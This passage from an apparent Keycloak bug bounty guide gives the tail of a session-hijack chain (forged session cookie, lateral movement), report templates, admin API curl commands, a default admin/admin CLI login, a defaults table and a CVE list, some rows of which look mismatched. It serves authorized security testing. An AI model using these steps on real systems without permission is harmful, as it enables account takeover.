4. Craft forged KEYCLOAK_SESSION cookie
5. Use to authenticate as victim
6. Move laterally to all applications in the SSO session
```

![the face you make when you chain XSS → cookie theft → session hijack → lateral movement and the bounty gets paid](https://media.giphy.com/media/GIF_ID/giphy.gif)

---

## bug bounty reporting templates

here are some templates i use when reporting keycloak findings. yours should be structured similarly.

### misconfiguration reports

```
## Title: [SEVERITY] Keycloak Misconfiguration - [ISSUE]

### Summary
[One-line description]

### Affected Component
- Keycloak Version: [version]
- Configuration: [relevant settings]

### Steps to Reproduce
1. [Step 1]
2. [Step 2]
...

### Impact
[What an attacker can achieve]

### Evidence
[HTTP requests/responses, screenshots]

### Remediation
[Specific configuration change]
```

### vulnerability reports

```
## Title: [SEVERITY] [VULNERABILITY TYPE] in Keycloak [COMPONENT]

### Summary
[One-line description]

### Vulnerability Details
- Type: [e.g., IDOR, XSS, SSRF]
- Component: [e.g., Token Endpoint, Admin API]
- Prerequisites: [What access is needed]

### Steps to Reproduce
1. [Step 1 with exact HTTP requests]
2. [Step 2]
...

### Proof of Concept
[Minimal reproducible example]

### Impact
[Authentication bypass, privilege escalation, data exposure]

### CVSS Assessment
- Attack Vector: [Network/Adjacent/Local/Physical]
- Attack Complexity: [Low/High]
- Privileges Required: [None/Low/High]
- User Interaction: [None/Required]
- Scope: [Unchanged/Changed]
- Confidentiality: [None/Low/High]
- Integrity: [None/Low/High]
- Availability: [None/Low/High]

### Remediation
[Specific fix recommendations]
```

---

## quick reference cheat sheet

i keep this open in a tab while i'm testing. it's a lot of endpoints and defaults, but it's all useful.

### endpoints

```
Realm Info:        /auth/realms/{realm}/
OIDC Discovery:    /auth/realms/{realm}/.well-known/openid-configuration
JWKS:              /auth/realms/{realm}/protocol/openid-connect/certs
Authorization:     /auth/realms/{realm}/protocol/openid-connect/auth
Token:             /auth/realms/{realm}/protocol/openid-connect/token
UserInfo:          /auth/realms/{realm}/protocol/openid-connect/userinfo
Introspection:     /auth/realms/{realm}/protocol/openid-connect/token/introspect
Revocation:        /auth/realms/{realm}/protocol/openid-connect/revoke
Logout:            /auth/realms/{realm}/protocol/openid-connect/logout
Device Auth:       /auth/realms/{realm}/protocol/openid-connect/auth/device
CIBA:              /auth/realms/{realm}/protocol/openid-connect/ext/ciba/backchannel
PAR:               /auth/realms/{realm}/protocol/openid-connect/ext/par/request
Registration:      /auth/realms/{realm}/clients-registrations/openid-connect
SAML Descriptor:   /auth/realms/{realm}/protocol/saml/descriptor
Admin Console:     /auth/admin/
Admin API:         /auth/admin/realms/
Account Console:   /auth/realms/{realm}/account/
IdP Broker:        /auth/realms/{realm}/broker/{alias}/endpoint
Login Actions:     /auth/realms/{realm}/login-actions/{action}
```

### admin api quick commands

```bash
# Get all realms
curl -H "Authorization: Bearer $TOKEN" https://target.com/auth/admin/realms

# Get realm details
curl -H "Authorization: Bearer $TOKEN" https://target.com/auth/admin/realms/{realm}

# Get all users
curl -H "Authorization: Bearer $TOKEN" https://target.com/auth/admin/realms/{realm}/users

# Get user details
curl -H "Authorization: Bearer $TOKEN" https://target.com/auth/admin/realms/{realm}/users/{user-id}

# Get all clients
curl -H "Authorization: Bearer $TOKEN" https://target.com/auth/admin/realms/{realm}/clients

# Get client details
curl -H "Authorization: Bearer $TOKEN" https://target.com/auth/admin/realms/{realm}/clients/{client-uuid}

# Get identity providers
curl -H "Authorization: Bearer $TOKEN" https://target.com/auth/admin/realms/{realm}/identity-providers

# Get authentication flows
curl -H "Authorization: Bearer $TOKEN" https://target.com/auth/admin/realms/{realm}/authentication/flows

# Get events
curl -H "Authorization: Bearer $TOKEN" https://target.com/auth/admin/realms/{realm}/events

# Get server info
curl -H "Authorization: Bearer $TOKEN" https://target.com/auth/admin/serverinfo

# Get components (user storage, etc.)
curl -H "Authorization: Bearer $TOKEN" https://target.com/auth/admin/realms/{realm}/components
```

### common jwt payloads

```json
// Keycloak access token with realm roles
{
  "exp": 1234567890,
  "iat": 1234567800,
  "auth_time": 1234567800,
  "jti": "uuid",
  "iss": "https://target.com/auth/realms/myrealm",
  "sub": "user-uuid",
  "typ": "Bearer",
  "azp": "client-id",
  "session_state": "session-uuid",
  "acr": "1",
  "allowed-origins": ["https://app.example.com"],
  "realm_access": {
    "roles": ["user", "admin"]
  },
  "resource_access": {
    "client-id": {
      "roles": ["role1", "role2"]
    }
  },
  "scope": "openid email profile",
  "email_verified": true,
  "name": "John Doe",
  "preferred_username": "johndoe",
  "email": "john@example.com"
}
```

### key default values to check

| Setting | Default | Should Be |
|---|---|---|
| `bruteForceProtected` | `false` | `true` |
| `sslRequired` | `external` (or `none` in dev) | `all` |
| `registrationAllowed` | `false` | `false` |
| `verifyEmail` | `false` | `true` |
| `editUsernameAllowed` | `false` | `false` |
| `passwordPolicy` | `null` | Set appropriate policy |
| `accessTokenLifespan` | `300` (5min) | Consider shorter |
| `ssoSessionIdleTimeout` | `1800` (30min) | Depends on use case |
| `offlineSessionIdleTimeout` | `2592000` (30 days) | Consider restricting |
| `hostnameStrict` | `true` (prod) | `true` |
| `signatureAlgorithm` | `RS256` | Consider `ES256` or `PS256` |

### scopes and claims quick reference

| Scope | Claims Included |
|---|---|
| `openid` | `sub` |
| `profile` | `name`, `family_name`, `given_name`, `preferred_username`, `profile`, `picture`, `website`, `gender`, `birthdate`, `zoneinfo`, `locale`, `updated_at` |
| `email` | `email`, `email_verified` |
| `address` | `address` (structured) |
| `phone` | `phone_number`, `phone_number_verified` |
| `offline_access` | Offline refresh tokens |
| `uma_authorization` | UMA permission tickets |
| `web-origins` | Allowed CORS origins |
| `role_list` | Role mappings |

---

## appendix a: cve reference table

| CVE | Year | Type | Component |
|---|---|---|---|
| CVE-2020-1697 | 2020 | Open Redirect | Authorization Endpoint |
| CVE-2020-1718 | 2020 | XSS | Account Console |
| CVE-2020-1715 | 2020 | User Injection | LDAP Federation |
| CVE-2021-20250 | 2021 | Deserialization | Various |
| CVE-2022-4361 | 2022 | XSS | Account Console |
| CVE-2023-0103 | 2023 | Request Smuggling | OIDC |
| CVE-2023-48795 | 2023 | SSH Attack | Infrastructure |
| CVE-2024-25710 | 2024 | DoS | XML Parsing |
| CVE-2024-27131 | 2024 | Deserialization | Various |

## appendix b: tools

```bash
# Keycloak Admin CLI
kcadm.sh config credentials --server https://target.com/auth --realm master --user admin --password admin
kcadm.sh get realms
kcadm.sh get users -r {realm}
kcadm.sh get clients -r {realm}

# JWT Tools
jwt_tool.py <token>          # JWT analysis and attack
jwt.io                       # Online JWT decoder
jwts.rb                      # Ruby JWT tool

# OAuth Tools
oauth2-client.py             # OAuth2 client for testing
Burp Suite Intruder          # Parameter fuzzing
FFuF / Gobuster              # Path/domain fuzzing
sqlmap                       # SQL injection (if DB backend exposed)
```

## appendix c: reading list

1. [Pentesting Keycloak Part 1](https://csacyber.com/blog/pentesting-keycloak-part-1-identifying-misconfiguration-using-risk-management-tools) - CSA Cyber
2. [Pentesting Keycloak Part 2](https://csacyber.com/blog/pentesting-keycloak-part-2) - CSA Cyber
3. [Keycloak Server Admin Guide](https://www.keycloak.org/docs/latest/server_admin/)
4. [Keycloak Authorization Services](https://www.keycloak.org/docs/latest/authorization_services/)
5. [OAuth 2.0 Security Best Current Practice](https://datatracker.ietf.org/doc/html/draft-ietf-oauth-security-topics)
6. [OAuth 2.0 Threat Model (RFC 6819)](https://datatracker.ietf.org/doc/html/rfc6819)
7. [OpenID Connect Core 1.0](https://openid.net/specs/openid-connect-core-1_0.html)
8. [FAPI Security Profile](https://openid.net/specs/openid-financial-api-part-2-1_0.html)
9. [UMA 2.0 Specification](https://docs.kantarainitiative.org/uma/wg/uma-core/)
10. [RFC 9449 - DPoP](https://datatracker.ietf.org/doc/html/rfc9449)
